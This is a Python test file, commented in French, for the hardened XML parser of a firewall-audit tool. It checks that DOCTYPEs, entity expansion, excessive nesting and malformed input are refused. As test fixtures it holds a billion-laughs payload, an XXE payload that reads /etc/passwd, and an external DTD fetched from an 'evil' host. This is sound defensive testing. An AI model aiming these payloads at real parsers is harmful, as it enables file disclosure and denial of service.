"""Tests de la lecture XML durcie (ADR-0008) : XXE, explosion d'entités, profondeur."""

import pytest
from lxml import etree  # test de la fabrique elle-même : seul import de lxml hors de src

from fwaudit.core import xml
from fwaudit.core.errors import ValidationError

BILLION_LAUGHS = b"""<?xml version="1.0"?>
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
 <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
]>
<config>&lol4;</config>
"""

XXE_FILE = b"""<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<config>&xxe;</config>
"""

XXE_NETWORK = b"""<?xml version="1.0"?>
<!DOCTYPE foo SYSTEM "http://example.com/evil.dtd">
<config/>
"""


@pytest.mark.parametrize("payload", [BILLION_LAUGHS, XXE_FILE, XXE_NETWORK])
def test_doctype_documents_are_refused(payload: bytes) -> None:
    with pytest.raises(ValidationError, match="DOCTYPE"):
        xml.parse_bytes(payload)


def test_utf16_doctype_is_refused_after_parsing() -> None:
    payload = XXE_FILE.replace(b'<?xml version="1.0"?>', b'<?xml version="1.0" encoding="UTF-16"?>')
    with pytest.raises(ValidationError):
        xml.parse_bytes(payload.decode().encode("utf-16"))


def test_parser_settings_do_not_resolve_entities() -> None:
    """Même sans le refus du DOCTYPE, l'analyseur seul ne développe aucune entité."""
    root = etree.fromstring(XXE_FILE, parser=xml.safe_parser())
    assert "root:" not in "".join(root.itertext())
    laughs = etree.fromstring(BILLION_LAUGHS, parser=xml.safe_parser())
    assert len("".join(laughs.itertext())) < 100


def test_malformed_document_is_refused() -> None:
    with pytest.raises(ValidationError, match="mal formé"):
        xml.parse_bytes(b"<config><unclosed></config>")


def test_too_deep_document_is_refused() -> None:
    depth = xml.MAX_DEPTH + 1
    payload = b"<a>" * depth + b"</a>" * depth
    with pytest.raises(ValidationError, match="profondeur"):
        xml.parse_bytes(payload)


def test_comments_and_processing_instructions_are_dropped() -> None:
    root = xml.parse_bytes(b"<config><!-- note --><?pi x?><a>1</a></config>")
    assert [child.tag for child in root] == ["a"]


def test_build_and_serialize() -> None:
    root = xml.new_element("racine", version="1.0")
    child = xml.sub_element(root, "entry", name="web")
    xml.sub_element(child, "ip-netmask", "192.0.2.10")
    text = xml.to_text(root)
    assert text.startswith('<racine version="1.0">\n  <entry name="web">')
    assert xml.to_text(xml.parse_bytes(text.encode()), pretty=False).count("192.0.2.10") == 1


def test_strip_whitespace_and_paths() -> None:
    root = xml.parse_bytes(b"<config>\n  <entry name='a'>\n    <x> v </x>\n  </entry>\n</config>")
    xml.strip_whitespace(root)
    assert xml.to_text(root, pretty=False) == '<config><entry name="a"><x> v </x></entry></config>'
    leaf = root[0][0]
    assert xml.path_of(leaf) == "/config/entry[@name='a']/x"
    assert xml.source_line(leaf) == 3
    assert xml.source_line(xml.new_element("x")) is None
